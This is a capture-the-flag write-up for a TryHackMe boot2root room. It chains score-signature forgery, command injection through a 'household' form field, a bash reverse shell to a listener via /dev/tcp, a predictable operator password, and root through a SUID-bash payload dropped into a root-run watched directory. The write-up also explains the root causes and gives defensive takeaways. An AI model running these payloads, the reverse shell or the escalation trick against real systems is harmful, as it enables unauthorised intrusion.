# Advent of Cyber 2026 — Side Quest 1: The Unwinnable Game

**Room:** AoC 2026 Side Quest 1 — *The Unwinnable Game* **Category:** Boot2Root **Difficulty:** Easy **Points:** 30 **Flags:** 5

---

## Story

Cypher Creek's ransom portal has been taunting the town for five years with a rigged reflex game: beat it, get your files back. Nobody ever wins — because nobody's *supposed* to win. This box starts by refusing to play fair, and ends with full root on the machine behind the portal.

---

## Recon

A standard full-port scan turns up two services:

```bash
export TARGET=10.49.170.129
nmap -sC -sV -p- --min-rate 2000 $TARGET -oN sq1-nmap
```

```
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu
31337/tcp open  http    Werkzeug/3.1.9 Python/3.12.3 — "Cypher Creek Ransom Portal"
```

Port `31337` ("elite") serves a Flask app styled as a carnival reflex game — hit the Bandit Yeti's cell before the timer runs out, and *maybe* the vault opens.

Pulling the page source shows two client-side scripts:

```bash
curl -s http://$TARGET:31337/ | grep -iE 'script|src='
```

```html
<script src="/static/sha256.js"></script>
<script src="/static/game.js"></script>
```

---

## Flag 1 — /vault — Breaking the game client-side

`game.js` reveals the entire scoring mechanism lives in the browser:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
...
const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
await fetch("/api/score", { method: "POST", body: JSON.stringify({ score: finalScore, sig }) });
```

The "server-side" verification is just an HMAC-SHA256 of the submitted score, signed with a **secret key that ships in the client-side JavaScript**. There's nothing stopping us from signing any score we like — including an impossible one — and submitting it directly, no browser required:

```python
import hmac, hashlib, requests, os

T = os.environ["TARGET"]
s = requests.Session()
score = 999999
sig = hmac.new(b"yeti-loves-round-numbers", str(score).encode(), hashlib.sha256).hexdigest()

r = s.post(f"http://{T}:31337/api/score", json={"score": score, "sig": sig})
print(r.status_code, r.text)
print(s.get(f"http://{T}:31337/vault").text)
```

```
200 {"message":"That's... not supposed to happen.","ok":true,"won":true}
```

Visiting `/vault` with the same session now returns the prize room:

```
Impossible. But here you are.
THM{never_trust_a_client_side_scoreboard}
```

**Root cause:** client-side trust. The game's "fairness" relied entirely on a secret that was shipped to every client. Any value signed with that secret is accepted — classic broken HMAC implementation where the signing key is exposed to the party being verified.

---

## Flag 2 — /home/relay/user.txt — Command injection in /api/recover

The vault page exposes a "file recovery" form that posts a `household` name to `/api/recover`. `vault.js` shows the request shape:

```js
const res = await fetch("/api/recover", {
  method: "POST",
  headers: { "Content-Type": "application/x-www-form-urlencoded" },
  body: "household=" + encodeURIComponent(household),
});
```

Note it's a **form-encoded POST**, not JSON — an early attempt sending JSON got back an empty-string match instead of an error, which was the tell:

```python
r = s.post(f"{B}/api/recover", data={"household": ";id"})
```

```json
{"output":"[recover] searching the Cypher Stream for ''...\n[recover] no bundle for '' in the stream.\n[recover] check the household name and try again.\nuid=1001(relay) gid=1001(relay) groups=1001(relay)\n"}
```

Our `;id` landed in a shell command and executed as the `relay` user — the `household` parameter is passed straight into a shell call with no sanitization. From here it's trivial to read the user flag:

```bash
rc 'id; cat /home/relay/user.txt'
```

```
uid=1001(relay) gid=1001(relay) groups=1001(relay)
THM{the_stream_gives_up_its_files}
```

**Root cause:** OS command injection — unsanitized user input concatenated into a shell command (confirmed later by `recover.sh`'s `name="$1"` being interpolated directly into a path with no quoting or validation).

A small `rc()` helper wraps the score-forge → vault → recover chain so every subsequent command is a one-liner:

```bash
rc() {
python3 - "$1" <<'PY'
import sys, hmac, hashlib, requests, os, json
T = os.environ["TARGET"]; B = f"http://{T}:31337"
s = requests.Session()
sig = hmac.new(b"yeti-loves-round-numbers", b"999999", hashlib.sha256).hexdigest()
s.post(f"{B}/api/score", json={"score": 999999, "sig": sig})
s.get(f"{B}/vault")
r = s.post(f"{B}/api/recover", data={"household": ";" + sys.argv[1]})
print(json.loads(r.text).get("output", r.text))
PY
}
```

---

## Flag 3 — /opt/cypher-stream/flag\_enum.txt — Enumerating the app directory

With arbitrary command execution as `relay`, a directory listing of the app's home turns up more than the recovery script:

```bash
rc 'ls -la /opt/cypher-stream'
```

```
-rwxr-x--- 1 relay relay   40 flag_enum.txt
-rwxr-x--- 1 relay relay  730 keygen.py
drwxr-x--- 2 relay relay 4096 queue
-rwxr-x--- 1 relay relay  876 recover.sh
-rw-r--r-- 1 root  root  1087 relay-maintenance-runner.py
```

```bash
rc 'cat /opt/cypher-stream/flag_enum.txt'
```

```
THM{the_key_was_hiding_in_the_comments}
```

The hint in the flag's own name ("hiding in the comments") pays off one step later, in `keygen.py`.

---

## Flag 4 — /home/operator/operator.txt — Predictable password rotation + a watched directory

Reading the remaining files in `/opt/cypher-stream` in one pass:

```bash
rc 'for f in relay-maintenance-runner.py keygen.py recover.sh; do echo "=== $f"; cat "/opt/cypher-stream/$f"; done'
```

Two files matter here:

**`keygen.py`** — a comment literally gives away the derivation scheme and the salt:

```python
# Internal tool. Regenerates the operator maintenance account's password
# whenever the relay is re-imaged... Derives from the box's own hostname
# plus our fixed rotation salt. Deterministic, no state to lose...
# Do not commit the salt anywhere public. (B.)

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    return hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()[:16]
```

Since we can already execute code as `relay`, we don't even need to reproduce the hash locally — we just run the script on the box, where `socket.gethostname()` resolves correctly:

```bash
rc 'python3 /opt/cypher-stream/keygen.py'
```

```
88986b5ea2e6d9c5
```

**`relay-maintenance-runner.py`** (running as root) explains *why* this password matters — it polls `/home/operator/maintenance/`, and `recover.sh`'s own comment ("the operator account is not trusted with sudo... anything needing root gets dropped in their maintenance directory instead") confirms the intended escalation path from `operator` to `root`. That part comes after we're actually logged in as `operator`.

With a reverse shell caught via `nc`:

```bash
nc -lvnp 4445
```

```bash
rc 'bash -c "bash -i >& /dev/tcp/10.49.138.40/4445 0>&1"'
```

```
relay@tryhackme-2404:~/relay-app$ su operator
Password: 88986b5ea2e6d9c5
```

Logging in as `operator` with the derived password and reading the flag:

```
THM{same_recipe_every_time}
```

**Root cause:** a "deterministic" secret derived from a fixed salt plus a low-entropy, attacker-knowable input (hostname) — and the derivation logic was readable by the low-privilege user it was meant to gate against. Hardcoded/predictable secrets in comments and source are just as bad as hardcoded secrets in config.

---

## Flag 5 — /root/root.txt — Root via the maintenance runner

The pieces are already on the table from Flag 4's enumeration:

- `relay-maintenance-runner.py` runs **as root**, in an infinite loop, every few seconds.
- It scans `/home/operator/maintenance/` for **regular files owned by the `operator` UID**.
- Any matching file gets executed with `/bin/bash` — then deleted.

As `operator`, this is a direct root primitive: drop a script owned by `operator` into their own maintenance directory, and root will run it unattended within seconds.

```bash
echo -e '#!/bin/bash\nchmod u+s /bin/bash' > /home/operator/maintenance/fix.sh
chmod +x /home/operator/maintenance/fix.sh
# wait a few seconds for the runner's poll loop
/bin/bash -p
cat /root/root.txt
```

(Any root-equivalent payload works here — SUID bash, appending an SSH key to `/root/.ssh/authorized_keys`, or just cat-ing the flag straight into a file operator can read.)

```
THM{the_yeti_trusted_too_soon}
```

**Root cause:** a privileged background process trusts file *ownership* as its only gate for "safe to run as root," while handing that same low-privileged account a writable drop directory with no content validation, signing, or review.

---

## Flag Summary

| # | Flag | Location | Vulnerability |
| --- | --- | --- | --- |
| 1 | THM{never\_trust\_a\_client\_side\_scoreboard} | /vault | Client-side-only HMAC secret → forged score signature |
| 2 | THM{the\_stream\_gives\_up\_its\_files} | /home/relay/user.txt | OS command injection in /api/recover (household param) |
| 3 | THM{the\_key\_was\_hiding\_in\_the\_comments} | /opt/cypher-stream/flag\_enum.txt | Post-exploitation enumeration of app directory |
| 4 | THM{same\_recipe\_every\_time} | /home/operator/operator.txt | Predictable password derived from hostname + hardcoded salt |
| 5 | THM{the\_yeti\_trusted\_too\_soon} | /root/root.txt | Root-run watcher trusts file ownership in a user-writable "maintenance" directory |

---

## Key Takeaways

1. **Never trust the client to enforce game rules, scoring, or authorization** — if the secret used to "prove" integrity ships to the browser, it isn't a secret.
2. **Form parameters passed into shell commands are command injection waiting to happen**, full stop — use parameterized subprocess calls (`subprocess.run([...], shell=False)`) and allow-list input.
3. **"Deterministic so nothing to leak" is a myth** if the derivation inputs and algorithm are both guessable/readable by the account you're trying to protect against.
4. **A privileged watcher that trusts file ownership** is only as safe as the directory it watches — if a lower-privileged account can write there, it can get its file run as root.

This chain is a clean end-to-end demonstration of how small, individually "low severity" issues (a client-exposed secret, an unsanitized form field, a predictable password, an overly trusting cron-like watcher) compound into full root.

---

*Writeup by https://github.com/yashbhure009*
